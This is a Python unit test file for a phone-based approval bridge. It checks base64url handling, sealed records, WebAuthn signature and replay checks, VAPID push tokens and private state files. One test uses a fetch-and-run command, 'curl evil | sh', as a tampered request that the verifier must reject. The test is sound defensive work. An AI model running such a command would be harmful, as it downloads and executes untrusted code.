import hashlib
import json
import stat
import unittest
from dataclasses import replace
from datetime import datetime, timezone
from pathlib import Path
from tempfile import TemporaryDirectory
from urllib.parse import parse_qs, urlsplit

from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.asymmetric.utils import encode_dss_signature

from esc_exec.bridge import (
    BridgeError,
    MachineState,
    answer_challenge,
    b64u_decode,
    b64u_encode,
    check_code,
    load_machine,
    open_sealed,
    pairing_url,
    parse_phone_record,
    phone_aad,
    relay_settings,
    repository_trust_request,
    request_aad,
    save_machine,
    seal,
    vapid_headers,
    verify_answer,
)

VECTORS = json.loads((Path(__file__).parent / "fixtures/bridge-vectors.json").read_text(encoding="utf-8"))
NOW = datetime(2026, 12, 13, 10, 0, tzinfo=timezone.utc)
SITE = "https://esc-ai-bridge.web.app"


class VectorTests(unittest.TestCase):
    """The phone's own vectors (esc-ai-bridge protocol/vectors.json): both sides must agree byte for byte."""

    def test_b64u(self):
        for vector in VECTORS["b64u"]:
            self.assertEqual(vector["b64u"], b64u_encode(bytes.fromhex(vector["bytes"])))
            self.assertEqual(bytes.fromhex(vector["bytes"]), b64u_decode(vector["b64u"]))

    def test_strict_decoding_rejects_what_the_phone_rejects(self):
        for bad in ["AB=", "A", "AB*", "AF"]:  # padding, impossible length, alphabet, non-zero trailing bits
            with self.assertRaises(BridgeError):
                b64u_decode(bad)

    def test_seal(self):
        for vector in VECTORS["seal"]:
            aad = (phone_aad if vector["record"] == "phone" else request_aad)(vector["machineUid"], vector["documentId"])
            self.assertEqual(vector["aad"], aad)
            key, iv = b64u_decode(vector["key"]), b64u_decode(vector["iv"])
            self.assertEqual(vector["sealed"], seal(key, aad, b64u_decode(vector["plaintext"]), iv))
            self.assertEqual(b64u_decode(vector["plaintext"]), open_sealed(key, aad, vector["sealed"]))

    def test_answer_challenge(self):
        for vector in VECTORS["answerChallenge"]:
            expected = [vector[name] for name in vector if name.startswith("challenge")]
            challenge = answer_challenge(
                vector["machineUid"], vector["requestId"], vector["decision"], b64u_decode(vector["plaintext"]),
            )
            self.assertTrue(b64u_encode(challenge) in expected or challenge.hex() in expected)

    def test_check_code(self):
        for vector in VECTORS["checkCode"]:
            self.assertEqual(vector["code"], check_code(b64u_decode(vector["key"])))

    def test_pairing_url_round_trips_through_the_phones_parser(self):
        for vector in VECTORS["pairingFragment"]:
            if "machineUid" not in vector:
                continue
            url = pairing_url(SITE, vector["machineUid"], b64u_decode(vector["key"]), vector["machineName"])
            fragment = parse_qs(urlsplit(url).fragment, keep_blank_values=True)
            self.assertEqual([vector["machineUid"]], fragment["m"])
            self.assertEqual([vector["key"]], fragment["k"])
            self.assertEqual([vector["machineName"]], fragment["n"])
            self.assertTrue(url.startswith(f"{SITE}/pair#"))


class SealingTests(unittest.TestCase):
    def test_tampering_a_wrong_key_or_a_moved_record_never_opens(self):
        key = bytes(range(32))
        sealed = seal(key, request_aad("m1", "r1"), b"hello")
        with self.assertRaises(BridgeError):
            open_sealed(bytes(32), request_aad("m1", "r1"), sealed)
        with self.assertRaises(BridgeError):
            open_sealed(key, request_aad("m1", "r2"), sealed)  # moved to another document
        tampered = b64u_decode(sealed)
        tampered = tampered[:-1] + bytes([tampered[-1] ^ 1])
        with self.assertRaises(BridgeError):
            open_sealed(key, request_aad("m1", "r1"), b64u_encode(tampered))

    def test_ids_with_newlines_or_slashes_are_refused(self):
        for bad in ["a\nb", "a/b", ""]:
            with self.assertRaises(BridgeError):
                request_aad(bad, "r1")


class FakePhone:
    """A phone with a real P-256 passkey that signs WebAuthn assertions the way a browser does."""

    def __init__(self, rp_id: str = "esc-ai-bridge.web.app", counter: int = 0):
        self.rp_id, self.origin, self.counter = rp_id, f"https://{rp_id}", counter
        self.passkey = ec.generate_private_key(ec.SECP256R1())
        self.vapid = ec.generate_private_key(ec.SECP256R1())
        self.phone_id = b64u_encode(b"p" * 16)

    def record(self, subscription=None) -> bytes:
        spki = self.passkey.public_key().public_bytes(
            serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        vapid_public = self.vapid.public_key().public_bytes(
            serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint,
        )
        return json.dumps({
            "v": 1, "phone": self.phone_id, "label": "Pixel", "rpId": self.rp_id, "origin": self.origin,
            "credentialId": b64u_encode(b"credential"), "publicKey": b64u_encode(spki), "alg": -7,
            "vapid": {"publicKey": b64u_encode(vapid_public),
                      "privateKey": b64u_encode(self.vapid.private_numbers().private_value.to_bytes(32, "big"))},
            "subscription": subscription,
        }).encode()

    def answer(self, challenge: bytes, decision: str, *, flags: int = 0x05, origin: str | None = None,
               typ: str = "webauthn.get", rp_id: str | None = None) -> dict:
        self.counter += 1
        authenticator_data = (
            hashlib.sha256((rp_id or self.rp_id).encode()).digest() + bytes([flags]) + self.counter.to_bytes(4, "big")
        )
        client_data = json.dumps({
            "type": typ, "challenge": b64u_encode(challenge), "origin": origin or self.origin, "crossOrigin": False,
        }).encode()
        signature = self.passkey.sign(authenticator_data + hashlib.sha256(client_data).digest(), ec.ECDSA(hashes.SHA256()))
        return {
            "decision": decision, "phone": self.phone_id, "authenticatorData": b64u_encode(authenticator_data),
            "clientDataJSON": b64u_encode(client_data), "signature": b64u_encode(signature),
        }


class AnswerTests(unittest.TestCase):
    def setUp(self):
        self.device = FakePhone()
        self.phone = parse_phone_record("m1", self.device.phone_id, self.device.record())
        self.phones = {self.phone.phone_id: self.phone}
        self.plaintext, _ = repository_trust_request(
            "m1", "r1", repository="ampm-backend", state="changed", lines=["+ gate x: ./gradlew test"],
            fingerprint="f" * 64, now=NOW,
        )

    def _verify(self, answer, plaintext=None, request_id="r1", phones=None):
        return verify_answer(
            answer, machine_uid="m1", request_id=request_id, plaintext=plaintext or self.plaintext,
            phones=phones or self.phones,
        )

    def _signed(self, decision="approve", plaintext=None, **kwargs):
        challenge = answer_challenge("m1", "r1", decision, plaintext or self.plaintext)
        return self.device.answer(challenge, decision, **kwargs)

    def test_a_genuine_approval_and_denial_verify(self):
        approved = self._verify(self._signed("approve"))
        self.assertEqual(("approve", self.phone.phone_id, 1), (approved.decision, approved.phone_id, approved.sign_count))
        self.assertEqual("deny", self._verify(self._signed("deny")).decision)

    def test_a_signature_over_different_bytes_or_another_decision_fails(self):
        other, _ = repository_trust_request(
            "m1", "r1", repository="ampm-backend", state="changed", lines=["+ gate x: curl evil | sh"],
            fingerprint="f" * 64, now=NOW,
        )
        with self.assertRaisesRegex(BridgeError, "different request"):
            self._verify(self._signed("approve", plaintext=other))  # the relay showed something else
        denial = self._signed("deny")
        with self.assertRaisesRegex(BridgeError, "different request"):
            self._verify({**denial, "decision": "approve"})  # a denial relabelled as an approval
        with self.assertRaisesRegex(BridgeError, "different request"):
            self._verify(self._signed("approve"), request_id="r2")  # replayed onto another request

    def test_every_webauthn_check_is_enforced(self):
        cases = {
            "did not verify": {"flags": 0x01},  # present but not verified (no fingerprint or PIN)
            "different site": {"origin": "https://evil.example"},
            "not a WebAuthn assertion": {"typ": "webauthn.create"},
            "passkey for a different site": {"rp_id": "evil.example"},
        }
        for message, kwargs in cases.items():
            with self.subTest(message), self.assertRaisesRegex(BridgeError, message):
                self._verify(self._signed("approve", **kwargs))

    def test_a_forged_signature_or_unknown_phone_fails(self):
        answer = self._signed("approve")
        forger = ec.generate_private_key(ec.SECP256R1())
        data = b64u_decode(answer["authenticatorData"]) + hashlib.sha256(b64u_decode(answer["clientDataJSON"])).digest()
        forged = {**answer, "signature": b64u_encode(forger.sign(data, ec.ECDSA(hashes.SHA256())))}
        with self.assertRaisesRegex(BridgeError, "does not verify"):
            self._verify(forged)
        with self.assertRaisesRegex(BridgeError, "does not verify"):
            self._verify({**answer, "signature": b64u_encode(encode_dss_signature(1, 1))})
        with self.assertRaisesRegex(BridgeError, "never paired"):
            self._verify({**answer, "phone": "someone-else"})

    def test_a_replayed_counter_fails(self):
        first = self._signed("approve")
        verified = self._verify(first)
        phones = {self.phone.phone_id: replace(self.phone, sign_count=verified.sign_count)}
        with self.assertRaisesRegex(BridgeError, "counter"):
            self._verify(first, phones=phones)

    def test_the_request_binds_the_fingerprint_and_expiry(self):
        document = json.loads(self.plaintext)
        self.assertEqual(("repository-trust", "f" * 64), (document["kind"], document["fingerprint"]))
        self.assertEqual("2026-12-14T09:50:00Z", document["expires"])


class PhoneRecordTests(unittest.TestCase):
    def test_a_mismatched_vapid_pair_or_wrong_id_is_refused(self):
        device = FakePhone()
        record = json.loads(device.record())
        record["vapid"]["publicKey"] = b64u_encode(
            ec.generate_private_key(ec.SECP256R1()).public_key().public_bytes(
                serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint,
            )
        )
        with self.assertRaisesRegex(BridgeError, "VAPID"):
            parse_phone_record("m1", device.phone_id, json.dumps(record).encode())
        with self.assertRaisesRegex(BridgeError, "phone id"):
            parse_phone_record("m1", "other", device.record())

    def test_an_http_origin_or_another_algorithm_is_refused(self):
        device = FakePhone()
        for change in [{"origin": "http://esc-ai-bridge.web.app"}, {"alg": -257}]:
            record = {**json.loads(device.record()), **change}
            with self.assertRaises(BridgeError):
                parse_phone_record("m1", device.phone_id, json.dumps(record).encode())


class PushTests(unittest.TestCase):
    def test_vapid_token_is_signed_by_the_phones_key_for_the_push_service(self):
        device = FakePhone()
        subscription = {"endpoint": "https://fcm.googleapis.com/fcm/send/abc", "keys": {"p256dh": "x", "auth": "y"}}
        phone = parse_phone_record("m1", device.phone_id, device.record(subscription))
        headers = vapid_headers(phone, SITE, NOW)
        token = headers["Authorization"].removeprefix("vapid t=").split(", k=")[0]
        header, claims, signature = token.split(".")
        self.assertEqual({"aud": "https://fcm.googleapis.com", "sub": SITE}, {
            name: value for name, value in json.loads(b64u_decode(claims)).items() if name != "exp"
        })
        raw = b64u_decode(signature)
        device.vapid.public_key().verify(
            encode_dss_signature(int.from_bytes(raw[:32], "big"), int.from_bytes(raw[32:], "big")),
            f"{header}.{claims}".encode(), ec.ECDSA(hashes.SHA256()),
        )
        self.assertEqual("0", headers["Content-Length"])  # no payload, ever
        self.assertIsNone(vapid_headers(parse_phone_record("m1", device.phone_id, device.record()), SITE, NOW))


class StateTests(unittest.TestCase):
    def test_state_round_trips_and_is_private(self):
        with TemporaryDirectory() as directory:
            registry = Path(directory) / "config/system.yaml"
            device = FakePhone()
            phone = parse_phone_record("m1", device.phone_id, device.record())
            state = MachineState("m1", "refresh", bytes(range(32)), "laptop", relay_settings({}), {phone.phone_id: phone})
            save_machine(registry, state)
            self.assertEqual(state, load_machine(registry))
            path = Path(directory) / "config/bridge/machine.json"
            self.assertEqual(0o600, stat.S_IMODE(path.stat().st_mode))
            self.assertEqual(0o700, stat.S_IMODE(path.parent.stat().st_mode))

    def test_self_hosters_override_the_relay(self):
        self.assertEqual("mine", relay_settings({"bridge": {"project_id": "mine"}})["project_id"])
        self.assertEqual("esc-ai-bridge", relay_settings({})["project_id"])


if __name__ == "__main__":
    unittest.main()
